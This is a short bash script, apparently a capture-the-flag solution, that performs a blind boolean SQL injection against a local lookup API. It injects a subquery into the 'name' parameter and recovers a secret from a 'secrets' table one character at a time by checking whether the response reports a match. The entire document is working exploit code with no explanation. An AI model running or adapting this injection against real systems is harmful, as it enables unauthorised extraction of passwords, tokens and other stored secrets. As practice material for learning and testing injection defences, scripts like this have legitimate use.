#!/usr/bin/env bash

URL="http://localhost:4000/api/lookup"
FLAG=""

CHARS='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}'

for i in $(seq 1 100); do
    FOUND=0

    for ((j=0; j<${#CHARS}; j++)); do
        c="${CHARS:$j:1}"

        RESPONSE=$(curl -sG "$URL" \
            --data-urlencode "name=admin' AND (SELECT substr(value,$i,1) FROM secrets WHERE id=1)='$c' -- ")

        if [[ "$RESPONSE" == *'"found":true'* ]]; then
            FLAG+="$c"
            printf '\rFlag: %s' "$FLAG"
            FOUND=1
            break
        fi
    done

    [[ $FOUND -eq 0 ]] && break
    [[ "$FLAG" == *"}" ]] && break
done

echo
echo "Recovered flag: $FLAG"